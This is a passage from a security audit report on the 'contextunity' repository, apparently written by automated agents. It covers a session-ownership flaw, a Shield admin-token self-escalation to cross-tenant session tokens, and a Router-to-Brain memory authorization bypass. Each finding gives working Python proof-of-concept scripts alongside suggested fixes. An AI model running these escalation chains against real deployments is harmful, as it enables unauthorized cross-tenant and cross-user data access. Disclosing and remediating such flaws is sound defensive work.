**Location 4:** `extensions/rag/src/contextunity/rag/core/auth.py` (lines 149-218)
  Existing ownership enforcement helper that should be reused by the AG-UI route
```
def verify_session_ownership(
    session_id: str,
    current_user: User,
    ctx: "AppContext | None" = None,
) -> None:
```


## Remediation

1. Enforce object ownership validation in `POST /agui` before any non-default session ID is used.
   - Resolve the application context before the streaming function performs work.
   - When `threadId` is supplied and the derived `session_id` is not `"default"`, call `verify_session_ownership(session_id, current_user, ctx=ctx)`.
   - Reject the request if the session does not belong to the authenticated user.

2. Apply the authorization check before both router invocation and persistence.
   - The session should be validated before passing `thread_id` to the router client.
   - The same validated session should be the only one eligible for `save_message(...)`.

3. Harden the session store as defense in depth.
   - Avoid auto-creating sessions from generic message-write helpers unless user ownership is explicitly bound.
   - Consider requiring session creation through dedicated authenticated APIs only.

4. Add regression tests.
   - Verify that a user cannot write to another user’s session through `/agui`.
   - Verify both existing-session and nonexistent-session cases.
   - Ensure route behavior stays consistent with `/sessions/{id}` authorization logic.

# Shield Project Admin Token Can Self-Escalate to Global Cross-Tenant Session Token

**ID:** vuln-0004
**Severity:** CRITICAL
**Found:** 2026-04-20 02:09:07 UTC
**Agent:** Shield Policy Escalation Reporting Agent
**Target:** contextunity repository (Shield service)
**Endpoint:** Shield PKIHandler.sync_project_policy; Shield PKIHandler.issue_session_token; ShieldDB.update_policy
**CVSS:** 9.6
**CVSS Vector:** AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:N

## Description

An authorization flaw was confirmed in the Shield PKI and policy-management workflow. A project-scoped Shield admin token can modify its own project policy to add administrative permissions, and the updated policy is then used by session-token issuance to mint a session token with unrestricted tenant scope.

The issue is not theoretical. Dynamic validation against the real Shield database and handler code demonstrated that a project created through the normal project bootstrap flow receives an `admin_token`. That token can invoke the policy update action to add `admin:read` to the project policy. A subsequent call to the session-token issuance flow, authenticated with the project’s valid HMAC bootstrap proof, returns an Ed25519-signed session token whose `allowed_tenants` field is empty.

Within the token model, an empty `allowed_tenants` value is interpreted as administrative unrestricted access. As a result, a project-level principal can transform a project-scoped trust relationship into a globally scoped session token that can access other tenants.

## Impact

A project-level principal with access to its normal Shield bootstrap materials can escalate from project-scoped access to a globally scoped session token that is accepted for other tenants.

This breaks tenant isolation and enables cross-tenant access under the project’s newly escalated token context. Depending on the downstream permissions enforced by consuming services, the impact includes unauthorized access to other tenants’ data, cross-tenant actions, and administrative abuse of platform resources. Because the token is minted through the intended Shield issuance flow and is cryptographically valid, downstream services will treat it as legitimate.

## Technical Analysis

The root cause is a three-part authorization design failure.

First, project bootstrap returns a project-scoped admin token to the project record returned by `create_project()`. That token is then accepted by `sync_project_policy()` as sufficient authority to rewrite the project’s `allowed_permissions` set.

Second, the policy write path does not validate or constrain the permissions that a project admin token may assign to its own project. The `set_permissions` action forwards attacker-controlled permission values directly into `update_policy()`, and the database layer writes them without filtering reserved or administrative permissions.

Third, `issue_session_token()` derives tenant scope from policy contents. If the project policy contains `admin:read` or `admin:write`, the handler sets `allowed_tenants` to an empty list. In the token model, an empty `allowed_tenants` tuple is treated as unrestricted access to all tenants. This converts a project-scoped administrative capability into a global cross-tenant token.

Dynamic validation confirmed the full chain. A project was created with `shield:session_token:issue` only. Before policy modification, the issued session token had `allowed_tenants` set to the project ID and `can_access_tenant("other-tenant")` returned `False`. After calling `sync_project_policy()` with the project’s own admin token to add `admin:read`, a new session token was issued for the same project. That token had `allowed_tenants` empty and `can_access_tenant("other-tenant")` returned `True`.

This is a confirmed broken authorization and privilege-escalation issue affecting Shield policy management and session-token issuance.

## Proof of Concept

To reproduce from the repository root:

1. Ensure the Python environment can import the repository packages from `packages/core/src` and `services/shield/src`.

2. Create a new Shield database, then create a project through the normal Shield project bootstrap flow:
   `create_project("projalpha", hmac_secret="bootstrap-secret-123", permissions=[Permissions.SHIELD_SESSION_TOKEN_ISSUE])`
   Confirm that the returned project record includes an `admin_token`.

3. Use the returned project admin token as a bearer token for the real `sync_project_policy()` handler and set:
   `permissions = ["shield:session_token:issue", "admin:read"]`
   Confirm that the response returns the updated permission list.

4. Build a valid project bootstrap HMAC proof with the project’s HMAC secret and call the real `issue_session_token()` handler for the same project.

5. Verify the returned session token with the project’s Ed25519 public key from Shield. Confirm that:
   the token permissions include `admin:read`,
   `allowed_tenants` is empty, and
   `can_access_tenant("other-tenant")` returns `True`.

6. For comparison, issue a session token before modifying the policy. Confirm that the baseline token has `allowed_tenants = (project_id,)` and `can_access_tenant("other-tenant")` returns `False`.

```python
import asyncio
import os
import sys
import tempfile
from types import SimpleNamespace

from cryptography.fernet import Fernet
from google.protobuf.struct_pb2 import Struct

sys.path.insert(0, "packages/core/src")
sys.path.insert(0, "services/shield/src")

from contextunity.core.permissions import Permissions
from contextunity.core.signing import HmacBackend
from contextunity.core.token_utils import verify_token_string
from contextunity.core.ed25519 import Ed25519Backend
from contextunity.shield.db import ShieldDB
from contextunity.shield.service.handlers.pki import PKIHandler


class FakeContext:
    def __init__(self, metadata):
        self._metadata = tuple(metadata)

    def invocation_metadata(self):
        return self._metadata


def make_response(payload):
    return SimpleNamespace(payload=payload)


def make_request(payload_dict):
    s = Struct()
    s.update(payload_dict)
    return SimpleNamespace(payload=s)


async def main():
    tmpdir = tempfile.mkdtemp(prefix="shield-poc-")
    db_path = os.path.join(tmpdir, "shield.db")
    master_key = Fernet.generate_key().decode()

    db = ShieldDB(db_path, master_key=master_key)
    project_id = "projalpha"
    record = db.create_project(
        project_id,
        hmac_secret="bootstrap-secret-123",
        permissions=[Permissions.SHIELD_SESSION_TOKEN_ISSUE],
    )

    print("Admin token returned during project creation:", bool(record.admin_token))

    handler = PKIHandler(db, make_response)

    bootstrap_backend = HmacBackend(project_id, record.hmac_secret)
    bootstrap_auth = dict(bootstrap_backend.get_auth_metadata())["authorization"]

    pub_b64, _algorithm, kid = db.get_public_key(project_id)
    verifier = Ed25519Backend(public_key_b64=pub_b64, kid=kid)

    baseline_resp = await handler.issue_session_token(
        make_request({"project_id": project_id}),
        FakeContext([("authorization", bootstrap_auth)]),
    )
    baseline_token = verify_token_string(baseline_resp.payload["session_token"], verifier)

    print("Baseline permissions:", baseline_resp.payload["permissions"])
    print("Baseline allowed_tenants:", baseline_token.allowed_tenants)
    print("Baseline other-tenant access:", baseline_token.can_access_tenant("other-tenant"))

    policy_change = await handler.sync_project_policy(
        make_request(
            {
                "project_id": project_id,
                "action": "set_permissions",
                "permissions": [Permissions.SHIELD_SESSION_TOKEN_ISSUE, Permissions.ADMIN_READ],
            }
        ),
        FakeContext([("authorization", f"Bearer {record.admin_token}")]),
    )

    print("Policy change response:", policy_change.payload)

    escalated_resp = await handler.issue_session_token(
        make_request({"project_id": project_id}),
        FakeContext([("authorization", bootstrap_auth)]),
    )
    escalated_token = verify_token_string(escalated_resp.payload["session_token"], verifier)

    print("Escalated permissions:", escalated_resp.payload["permissions"])
    print("Escalated allowed_tenants:", escalated_token.allowed_tenants)
    print("Escalated other-tenant access:", escalated_token.can_access_tenant("other-tenant"))


if __name__ == "__main__":
    asyncio.run(main())
```

## Code Analysis

**Location 1:** `services/shield/src/contextunity/shield/service/handlers/pki.py` (lines 211-215)
  Project admin token can directly rewrite project permissions with attacker-controlled values
```
        match action:
            case "set_permissions":
                perms = payload.get("permissions", [])
                policy = self._db.update_policy(project_id, only_permissions=perms)
                return self._respond({"status": "ok", "allowed_permissions": list(policy.allowed_permissions)})
```
**Suggested Fix:**
```diff
-         match action:
-             case "set_permissions":
-                 perms = payload.get("permissions", [])
-                 policy = self._db.update_policy(project_id, only_permissions=perms)
-                 return self._respond({"status": "ok", "allowed_permissions": list(policy.allowed_permissions)})
+         match action:
+             case "set_permissions":
+                 perms = [str(p).strip() for p in payload.get("permissions", []) if str(p).strip()]
+                 if any(
+                     p.startswith("admin:") or p.startswith("shield:policy:") or p.startswith("shield:project_key:")
+                     for p in perms
+                 ):
+                     return self._respond(
+                         {"error": "forbidden", "message": "Project admin token cannot grant reserved administrative permissions"}
+                     )
+                 policy = self._db.update_policy(project_id, only_permissions=perms)
+                 return self._respond({"status": "ok", "allowed_permissions": list(policy.allowed_permissions)})
```

**Location 2:** `services/shield/src/contextunity/shield/service/handlers/pki.py` (lines 128-130)
  Project policy content is converted into global tenant scope during session issuance
```
        # Determine if project has administrative access (empty allowed_tenants = all tenants)
        is_admin = "admin:read" in permissions or "admin:write" in permissions
        allowed_tenants = [] if is_admin else [project_id]
```
**Suggested Fix:**
```diff
-         # Determine if project has administrative access (empty allowed_tenants = all tenants)
-         is_admin = "admin:read" in permissions or "admin:write" in permissions
-         allowed_tenants = [] if is_admin else [project_id]
+         # Session tokens issued from a project bootstrap proof must remain bound to that project.
+         # Cross-tenant scope must only be minted by a separate platform-admin workflow.
+         allowed_tenants = [project_id]
```

**Location 3:** `services/shield/src/contextunity/shield/db/policy.py` (lines 88-107)
  Database policy layer writes reserved permissions without validation
```
        if only_permissions is not None:
            conn.execute(
                "UPDATE project_policies SET allowed_permissions = ?, updated_at = ? WHERE project_id = ?",
                (json.dumps(only_permissions), now, project_id),
            )
        elif add_allow or remove_allow:
            allowed = list(policy.allowed_permissions)
            if add_allow:
                for a in add_allow:
                    if a not in allowed:
                        allowed.append(a)
            if remove_allow:
                for r in remove_allow:
                    if r in allowed:
                        allowed.remove(r)

            conn.execute(
                "UPDATE project_policies SET allowed_permissions = ?, updated_at = ? WHERE project_id = ?",
                (json.dumps(allowed), now, project_id),
            )
```
**Suggested Fix:**
```diff
-         if only_permissions is not None:
-             conn.execute(
-                 "UPDATE project_policies SET allowed_permissions = ?, updated_at = ? WHERE project_id = ?",
-                 (json.dumps(only_permissions), now, project_id),
-             )
-         elif add_allow or remove_allow:
-             allowed = list(policy.allowed_permissions)
-             if add_allow:
-                 for a in add_allow:
-                     if a not in allowed:
-                         allowed.append(a)
-             if remove_allow:
-                 for r in remove_allow:
-                     if r in allowed:
-                         allowed.remove(r)
- 
-             conn.execute(
-                 "UPDATE project_policies SET allowed_permissions = ?, updated_at = ? WHERE project_id = ?",
-                 (json.dumps(allowed), now, project_id),
-             )
+         if only_permissions is not None:
+             normalized = [str(p).strip() for p in only_permissions if str(p).strip()]
+             if any(
+                 p.startswith("admin:") or p.startswith("shield:policy:") or p.startswith("shield:project_key:")
+                 for p in normalized
+             ):
+                 raise ValueError("Project policy cannot grant reserved administrative permissions")
+             conn.execute(
+                 "UPDATE project_policies SET allowed_permissions = ?, updated_at = ? WHERE project_id = ?",
+                 (json.dumps(normalized), now, project_id),
+             )
+         elif add_allow or remove_allow:
+             allowed = list(policy.allowed_permissions)
+             if add_allow:
+                 normalized_add = [str(a).strip() for a in add_allow if str(a).strip()]
+                 if any(
+                     a.startswith("admin:") or a.startswith("shield:policy:") or a.startswith("shield:project_key:")
+                     for a in normalized_add
+                 ):
+                     raise ValueError("Project policy cannot grant reserved administrative permissions")
+                 for a in normalized_add:
+                     if a not in allowed:
+                         allowed.append(a)
+             if remove_allow:
+                 for r in remove_allow:
+                     if r in allowed:
+                         allowed.remove(r)
+ 
+             conn.execute(
+                 "UPDATE project_policies SET allowed_permissions = ?, updated_at = ? WHERE project_id = ?",
+                 (json.dumps(allowed), now, project_id),
+             )
```

**Location 4:** `services/shield/src/contextunity/shield/db/pki.py` (lines 102-113)
  Project bootstrap returns the project-scoped admin token used in the escalation chain
```
        return ProjectKeyRecord(
            project_id=project_id,
            kid=kid,
            public_key_b64=pub_b64,
            algorithm="ed25519",
            hmac_secret=hmac_secret,
            admin_token=admin_token,
            admin_token_hash=admin_token_hash,
            created_at=now,
            rotated_at=now,
            rotation_count=0,
        )
```

**Location 5:** `packages/core/src/contextunity/core/tokens.py` (lines 81-96)
  Token semantics treat empty tenant scope as unrestricted cross-tenant access
```
    def can_access_tenant(self, tenant_id: str) -> bool:
        """Check if token is authorized to access a given tenant.

        Returns True if:
        - allowed_tenants is empty (admin token — unrestricted), OR
        - tenant_id is in allowed_tenants

        Returns False if:
        - tenant_id is empty/falsy (abuse prevention)
        - tenant_id is not in allowed_tenants
        """
        if not tenant_id:
            return False  # Empty tenant_id is never allowed
        if not self.allowed_tenants:
            return True  # Admin token — all tenants
        return tenant_id in self.allowed_tenants
```


## Remediation

1. Prevent project-scoped policy self-escalation.
Restrict `sync_project_policy(action="set_permissions")` so project-scoped admin tokens cannot assign reserved administrative or platform-control permissions such as `admin:*`, Shield policy-management permissions, or project-key management permissions. Only a separate higher-trust platform administration path should be able to grant those permissions.

2. Enforce permission validation in the database policy layer.
Add validation inside `update_policy()` so forbidden permissions cannot be written even if a future caller bypasses the handler-level checks. The database layer should reject reserved permissions rather than blindly persisting attacker-controlled values.

3. Keep project-issued session tokens tenant-bound.
`issue_session_token()` should not derive global tenant scope from the presence of `admin:read` or `admin:write` in a project policy. Session tokens issued from project bootstrap proof should remain scoped to the project tenant unless a distinct platform-admin issuance path is intentionally used.

4. Review project bootstrap secrets and tokens.
Rotate any project admin tokens and HMAC secrets that were exposed to untrusted project operators. Reissue session tokens after remediation.

5. Add regression coverage.
Add tests that verify a project admin token cannot grant reserved administrative permissions, and that issued project session tokens remain tenant-scoped even if the project policy contains elevated permissions.


# Router-to-Brain Memory Authorization Bypass via Unscoped Service Token

**ID:** vuln-0005
**Severity:** HIGH
**Found:** 2026-04-20 02:24:21 UTC
**Agent:** Brain Memory AuthZ Reporting Agent
**Target:** contextunity
**Endpoint:** services/router/src/contextunity/router/cortex/graphs/compiler/platform_tools/brain.py, services/brain/src/contextunity/brain/service/helpers.py, packages/core/src/contextunity/core/tokens.py
**CVSS:** 8.3
**CVSS Vector:** AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:L

## Description

A broken authorization vulnerability was identified in the Router-to-Brain memory execution path.

The Router registers `brain_memory_read` and `brain_memory_write` as runtime platform tools and executes them with a Brain client created from a cached Router→Brain service token rather than the caller’s user-bound `ContextToken`. The same executors accept `user_id` from node configuration or graph state and forward it directly to Brain memory APIs.

On the Brain side, `validate_user_access()` only enforces subject binding when the token contains a non-null `user_id`. Service tokens minted for Router→Brain calls have `user_id=None`, so they bypass user-level authorization checks while still carrying `memory:read` and `memory:write` permissions. In addition, the service token factory defaults `allowed_tenants` to an empty tuple, which is explicitly treated as unrestricted tenant scope.

As a result, a caller able to reach the affected Router platform tools can cause Brain memory operations to run under a broadly scoped service token while supplying another user’s identifier. This enables unauthorized read and write access to another user’s episodic memory and facts.

## Impact

Successful exploitation allows an authenticated actor with access to the affected Router graph or tool path to read or modify another user’s memory records without possessing that user’s identity-bound token.

Business impact includes:
- Unauthorized disclosure of stored conversation history, facts, and personalized memory data
- Unauthorized modification or poisoning of another user’s memory state, affecting downstream prompts, recommendations, and workflow decisions
- Increased blast radius because the Router→Brain service token is globally scoped across tenants; if any tenant selector reaches Brain through a caller-influenced path, the same design can extend beyond a single tenant boundary

This undermines user isolation and materially weakens tenant isolation guarantees around memory-backed workflows.

## Technical Analysis

The vulnerability is caused by the interaction of three implementation choices.

First, the Router’s Brain platform tool implementation creates Brain clients with `get_brain_service_token()` instead of the caller’s token. In `services/router/src/contextunity/router/cortex/graphs/compiler/platform_tools/brain.py`, `_get_brain_client()` constructs `BrainClient(tenant_id=tenant_id, token=get_brain_service_token())`. The same file derives `user_id` from `config.user_id` or `state.get("user_id", "anonymous")` in both `_brain_memory_read_executor()` and `_brain_memory_write_executor()`.

Second, the Router’s Brain service token factory resolves to `get_brain_service_token("router")`, which in turn calls `mint_service_token()` without an `allowed_tenants` argument. In `packages/core/src/contextunity/core/tokens.py`, `mint_service_token()` defaults `allowed_tenants` to `()`, and the `ContextToken` contract documents an empty tenant list as admin/all-tenant scope.

Third, the Brain authorization helper does not bind service tokens to a user. In `services/brain/src/contextunity/brain/service/helpers.py`, `validate_user_access()` only performs a user equality check when `token.user_id is not None`. For tokens with `user_id=None`, no user-scoped restriction is applied. The Brain memory handlers call this helper before storage access, so the ineffective check directly governs `AddEpisode`, `GetRecentEpisodes`, `UpsertFact`, and `GetUserFacts`.

Dynamic validation was performed against the real code paths. Importing the live token factory returned a Router service token with:
- `token_id = "router-brain-service"`
- `permissions = ["brain:read", "brain:write", "memory:read", "memory:write", "trace:write", "worker:execute"]`
- `allowed_tenants = []`
- `user_id = None`

Using the live Brain helper code, `validate_user_access(service_token, "victim-user", None)` passed and `validate_tenant_access(service_token, "victim-tenant", None)` passed. A full gate-stack simulation using the real helper functions also passed for read and write operations against arbitrary user identifiers. A control token bound to `user_id="alice"` correctly failed for cross-user access and failed for a different tenant. This confirms the authorization bypass is real and not a false positive.

The root cause is therefore an authorization design mismatch: a broad service token is used for user-scoped memory actions, and the Brain authorization layer treats service tokens as exempt from user binding.

## Proof of Concept

To reproduce:

1. Identify the Router Brain platform tool path for `brain_memory_read` or `brain_memory_write`.
2. Confirm that the executor sources `user_id` from `config.user_id` or `state["user_id"]` and creates the Brain client with `get_brain_service_token()`.
3. Import the live Router→Brain token factory and the live Brain helper code.
4. Mint the Router service token with `get_brain_service_token("router")`.
5. Observe that the returned token has `allowed_tenants = ()` and `user_id = None`.
6. Call the Brain authorization helpers with that token:
   - `validate_user_access(service_token, "victim-user", None)`
   - `validate_tenant_access(service_token, "victim-tenant", None)`
   Both checks succeed.
7. Run the same checks with a user-bound token for comparison. Cross-user and cross-tenant requests are denied for the user-bound token but accepted for the Router service token.
8. This demonstrates that Router-originated memory actions can be authorized for arbitrary `user_id` values when the Router platform tool uses the service token path.

The following script reproduces the validated behavior directly from the repository source.

```python
import importlib.util
import sys
from pathlib import Path

sys.path.insert(0, "packages/core/src")

from contextunity.core.permissions import Permissions
from contextunity.core.tokens import ContextToken, get_brain_service_token

helpers_path = Path("services/brain/src/contextunity/brain/service/helpers.py")
spec = importlib.util.spec_from_file_location("brain_helpers_direct", helpers_path)
helpers = importlib.util.module_from_spec(spec)
spec.loader.exec_module(helpers)

service_token = get_brain_service_token("router")
print("Router service token")
print(" token_id:", service_token.token_id)
print(" permissions:", list(service_token.permissions))
print(" allowed_tenants:", list(service_token.allowed_tenants))
print(" user_id:", service_token.user_id)
print(" can_access victim tenant:", service_token.can_access_tenant("victim-tenant"))
print(" can_access other tenant:", service_token.can_access_tenant("other-tenant"))
print()

print("Service-token authorization checks")
helpers.validate_user_access(service_token, "victim-user", None)
helpers.validate_tenant_access(service_token, "victim-tenant", None)
helpers.validate_token_for_read(None, service_token, None, required_permission=Permissions.MEMORY_READ)
helpers.validate_token_for_write(None, service_token, None, required_permission=Permissions.MEMORY_WRITE)
print(" passed arbitrary user and tenant checks")
print()

user_token = ContextToken(
    token_id="user-token",
    permissions=(Permissions.MEMORY_READ, Permissions.MEMORY_WRITE),
    allowed_tenants=("victim-tenant",),
    user_id="alice",
)

print("User-bound control token")
print(" token_id:", user_token.token_id)
print(" permissions:", list(user_token.permissions))
print(" allowed_tenants:", list(user_token.allowed_tenants))
print(" user_id:", user_token.user_id)
print()

print("Control checks")
helpers.validate_user_access(user_token, "alice", None)
print(" matching user: passed")

try:
    helpers.validate_user_access(user_token, "bob", None)
    print(" cross-user: UNEXPECTED PASS")
except Exception as exc:
    print(" cross-user denied as expected:", exc)

try:
    helpers.validate_tenant_access(user_token, "other-tenant", None)
    print(" cross-tenant: UNEXPECTED PASS")
except Exception as exc:
    print(" cross-tenant denied as expected:", exc)
```

## Code Analysis

**Location 1:** `services/router/src/contextunity/router/cortex/graphs/compiler/platform_tools/brain.py` (lines 26-37)
  Router memory tools use a broad Router→Brain service token instead of the caller token
```
def _get_brain_client(tenant_id: str):
    """Get or create BrainClient for a specific tenant."""
    if tenant_id not in _brain_clients:
        from contextunity.core.sdk import BrainClient

        from contextunity.router.core.brain_token import get_brain_service_token

        _brain_clients[tenant_id] = BrainClient(
            tenant_id=tenant_id,
            token=get_brain_service_token(),
        )
    return _brain_clients[tenant_id]
```
**Suggested Fix:**
```diff
- def _get_brain_client(tenant_id: str):
-     """Get or create BrainClient for a specific tenant."""
-     if tenant_id not in _brain_clients:
-         from contextunity.core.sdk import BrainClient
- 
-         from contextunity.router.core.brain_token import get_brain_service_token
- 
-         _brain_clients[tenant_id] = BrainClient(
-             tenant_id=tenant_id,
-             token=get_brain_service_token(),
-         )
-     return _brain_clients[tenant_id]
+ def _get_brain_client(tenant_id: str, access_token):
+     """Get BrainClient for a specific tenant using the caller token."""
+     from contextunity.core.sdk import BrainClient
+ 
+     return BrainClient(
+         tenant_id=tenant_id,
+         token=access_token,
+     )
```

**Location 2:** `services/router/src/contextunity/router/cortex/graphs/compiler/platform_tools/brain.py` (lines 152-176)
  Memory read executor accepts caller-controlled user_id and forwards it under the service token
```
async def _brain_memory_read_executor(
    state: dict[str, Any], config: BrainMemoryReadConfig
) -> dict[str, Any]:
    """Read episodic memory and user facts."""
    tenant_id = resolve_tenant_from_state(state, binding="brain_memory_read")
    user_id = config.user_id or state.get("user_id", "anonymous")

    client = _get_brain_client(tenant_id)

    episodes = await client.get_recent_episodes(
        tenant_id=tenant_id,
        user_id=user_id,
        limit=config.last_n,
    )

    facts = await client.get_user_facts(
        tenant_id=tenant_id,
        user_id=user_id,
    )

    return {
        "episodes": episodes,
        "facts": facts,
        "user_id": user_id,
    }
```
**Suggested Fix:**
```diff
- async def _brain_memory_read_executor(
-     state: dict[str, Any], config: BrainMemoryReadConfig
- ) -> dict[str, Any]:
-     """Read episodic memory and user facts."""
-     tenant_id = resolve_tenant_from_state(state, binding="brain_memory_read")
-     user_id = config.user_id or state.get("user_id", "anonymous")
- 
-     client = _get_brain_client(tenant_id)
- 
-     episodes = await client.get_recent_episodes(
-         tenant_id=tenant_id,
-         user_id=user_id,
-         limit=config.last_n,
-     )
- 
-     facts = await client.get_user_facts(
-         tenant_id=tenant_id,
-         user_id=user_id,
-     )
- 
-     return {
-         "episodes": episodes,
-         "facts": facts,
-         "user_id": user_id,
-     }
+ async def _brain_memory_read_executor(
+     state: dict[str, Any], config: BrainMemoryReadConfig
+ ) -> dict[str, Any]:
+     """Read episodic memory and user facts."""
+     tenant_id = resolve_tenant_from_state(state, binding="brain_memory_read")
+     access_token = state.get("__token__")
+     token_user_id = getattr(access_token, "user_id", None)
+     if token_user_id is None:
+         raise PermissionError("brain_memory_read requires a user-bound token")
+     user_id = token_user_id
+ 
+     client = _get_brain_client(tenant_id, access_token)
+ 
+     episodes = await client.get_recent_episodes(
+         tenant_id=tenant_id,
+         user_id=user_id,
+         limit=config.last_n,
+     )
+ 
+     facts = await client.get_user_facts(
+         tenant_id=tenant_id,
+         user_id=user_id,
+     )
+ 
+     return {
+         "episodes": episodes,
+         "facts": facts,
+         "user_id": user_id,
+     }
```

**Location 3:** `services/router/src/contextunity/router/cortex/graphs/compiler/platform_tools/brain.py` (lines 179-208)
  Memory write executor accepts caller-controlled user_id and writes memory under the service token
```
async def _brain_memory_write_executor(
    state: dict[str, Any], config: BrainMemoryWriteConfig
) -> dict[str, Any]:
    """Write episodic memory."""
    tenant_id = resolve_tenant_from_state(state, binding="brain_memory_write")
    user_id = config.user_id or state.get("user_id", "anonymous")
    session_id = state.get("session_id", "")

    # Extract content to remember
    content = state.get("final_output", state.get("messages", [{}])[-1:])
    if isinstance(content, dict):
        content = str(content)
    elif isinstance(content, list) and content:
        msg = content[-1]
        content = msg.get("content", str(msg)) if isinstance(msg, dict) else str(msg)

    client = _get_brain_client(tenant_id)

    episode_id = await client.add_episode(
        tenant_id=tenant_id,
        user_id=user_id,
        content=str(content),
        session_id=session_id,
    )

    return {
        "success": True,
        "episode_id": episode_id,
        "user_id": user_id,
    }
```
**Suggested Fix:**
```diff
- async def _brain_memory_write_executor(
-     state: dict[str, Any], config: BrainMemoryWriteConfig
- ) -> dict[str, Any]:
-     """Write episodic memory."""
-     tenant_id = resolve_tenant_from_state(state, binding="brain_memory_write")
-     user_id = config.user_id or state.get("user_id", "anonymous")
-     session_id = state.get("session_id", "")
- 
-     # Extract content to remember
-     content = state.get("final_output", state.get("messages", [{}])[-1:])
-     if isinstance(content, dict):
-         content = str(content)
-     elif isinstance(content, list) and content:
-         msg = content[-1]
-         content = msg.get("content", str(msg)) if isinstance(msg, dict) else str(msg)
- 
-     client = _get_brain_client(tenant_id)
- 
-     episode_id = await client.add_episode(
-         tenant_id=tenant_id,
-         user_id=user_id,
-         content=str(content),
-         session_id=session_id,
-     )
- 
-     return {
-         "success": True,
-         "episode_id": episode_id,
-         "user_id": user_id,
-     }
+ async def _brain_memory_write_executor(
+     state: dict[str, Any], config: BrainMemoryWriteConfig
+ ) -> dict[str, Any]:
+     """Write episodic memory."""
+     tenant_id = resolve_tenant_from_state(state, binding="brain_memory_write")
+     access_token = state.get("__token__")
+     token_user_id = getattr(access_token, "user_id", None)
+     if token_user_id is None:
+         raise PermissionError("brain_memory_write requires a user-bound token")
+     user_id = token_user_id
+     session_id = state.get("session_id", "")
+ 
+     # Extract content to remember
+     content = state.get("final_output", state.get("messages", [{}])[-1:])
+     if isinstance(content, dict):
+         content = str(content)
+     elif isinstance(content, list) and content:
+         msg = content[-1]
+         content = msg.get("content", str(msg)) if isinstance(msg, dict) else str(msg)
+ 
+     client = _get_brain_client(tenant_id, access_token)
+ 
+     episode_id = await client.add_episode(
+         tenant_id=tenant_id,
+         user_id=user_id,
+         content=str(content),
+         session_id=session_id,
+     )
+ 
+     return {
+         "success": True,
+         "episode_id": episode_id,
+         "user_id": user_id,
+     }
```

**Location 4:** `services/brain/src/contextunity/brain/service/helpers.py` (lines 180-210)
  Brain-side user authorization does not restrict service tokens with user_id=None
```
def validate_user_access(
    token: Optional[ContextToken],
    user_id: str | None,
    context: grpc.ServicerContext,
) -> None:
    """Validate the token grants access to the specified user_id.

    Args:
        token: The ContextToken to validate.
        user_id: Target user_id from the request payload.
        context: gRPC servicer context.

    Raises:
        grpc.RpcError with PERMISSION_DENIED if cross-user access attempted.
    """
    # Security is always enforced.

    if token is None:
        return  # No token → handled by validate_token_for_*

    if hasattr(token, "user_id") and token.user_id is not None:
        if user_id is None:
            raise ContextUnityError(
                code="PERMISSION_DENIED",
                message="Tenant-wide access denied for user-bound token. Must specify matching user_id.",
            )
        if token.user_id != user_id:
            raise ContextUnityError(
                code="PERMISSION_DENIED",
                message=f"Cross-user access denied. Token user: {token.user_id}, Requested: {user_id}",
            )
```
**Suggested Fix:**
```diff
- def validate_user_access(
-     token: Optional[ContextToken],
-     user_id: str | None,
-     context: grpc.ServicerContext,
- ) -> None:
-     """Validate the token grants access to the specified user_id.
- 
-     Args:
-         token: The ContextToken to validate.
-         user_id: Target user_id from the request payload.
-         context: gRPC servicer context.
- 
-     Raises:
-         grpc.RpcError with PERMISSION_DENIED if cross-user access attempted.
-     """
-     # Security is always enforced.
- 
-     if token is None:
-         return  # No token → handled by validate_token_for_*
- 
-     if hasattr(token, "user_id") and token.user_id is not None:
-         if user_id is None:
-             raise ContextUnityError(
-                 code="PERMISSION_DENIED",
-                 message="Tenant-wide access denied for user-bound token. Must specify matching user_id.",
-             )
-         if token.user_id != user_id:
-             raise ContextUnityError(
-                 code="PERMISSION_DENIED",
-                 message=f"Cross-user access denied. Token user: {token.user_id}, Requested: {user_id}",
-             )
+ def validate_user_access(
+     token: Optional[ContextToken],
+     user_id: str | None,
+     context: grpc.ServicerContext,
+ ) -> None:
+     """Validate the token grants access to the specified user_id.
+ 
+     Args:
+         token: The ContextToken to validate.
+         user_id: Target user_id from the request payload.
+         context: gRPC servicer context.
+ 
+     Raises:
+         grpc.RpcError with PERMISSION_DENIED if cross-user access attempted.
+     """
+     # Security is always enforced.
+ 
+     if token is None:
+         return  # No token → handled by validate_token_for_*
+ 
+     if getattr(token, "user_id", None) is None:
+         if user_id is not None:
+             raise ContextUnityError(
+                 code="PERMISSION_DENIED",
+                 message="User-scoped access requires a user-bound token.",
+             )
+         return
+ 
+     if user_id is None:
+         raise ContextUnityError(
+             code="PERMISSION_DENIED",
+             message="Tenant-wide access denied for user-bound token. Must specify matching user_id.",
+         )
+     if token.user_id != user_id:
+         raise ContextUnityError(
+             code="PERMISSION_DENIED",
+             message=f"Cross-user access denied. Token user: {token.user_id}, Requested: {user_id}",
+         )
```

**Location 5:** `packages/core/src/contextunity/core/tokens.py` (lines 293-299)
  Service tokens default to unrestricted tenant scope when allowed_tenants is omitted
```
def mint_service_token(
    token_id: str,
    *,
    permissions: Iterable[str],
    ttl_s: float = _DEFAULT_SERVICE_TTL,
    allowed_tenants: Iterable[str] = (),
) -> ContextToken:
```

**Location 6:** `packages/core/src/contextunity/core/tokens.py` (lines 384-407)
  Router Brain service token is minted without tenant restriction and with memory permissions
```
def get_brain_service_token(caller: str) -> ContextToken:
    """Return a cached service→Brain ContextToken with caller-appropriate permissions.

    Replaces per-service ``core/brain_token.py`` files. Each caller gets
    precisely the minimum permissions it needs.

    Args:
        caller: Service name (``"router"``, ``"worker"``, ``"view"``,
                ``"commerce"``, ``"zero"``).

    Example::

        from contextunity.core.tokens import get_brain_service_token

        token = get_brain_service_token("router")
        client = BrainClient(host=endpoint, token=token)
    """
    permissions = _BRAIN_PERMISSION_MAP.get(caller)
    if permissions is None:
        raise ValueError(f"Unknown Brain service caller: {caller!r}. Known callers: {sorted(_BRAIN_PERMISSION_MAP)}")
    return mint_service_token(
        f"{caller}-brain-service",
        permissions=permissions,
    )
```


## Remediation

1. Stop using the Router-wide service token for user-scoped Brain memory operations.
   Pass the caller’s user-bound `ContextToken` from Router execution state into `BrainClient` for `brain_memory_read` and `brain_memory_write` so Brain receives the real subject identity.

2. Bind memory operations to the caller’s identity in the Router executor.
   For memory read and write tools, derive `user_id` from the authenticated token and reject requests that do not carry a user-bound token. Do not accept `user_id` from graph state or config for standard user-scoped memory operations.

3. Harden Brain-side authorization as defense in depth.
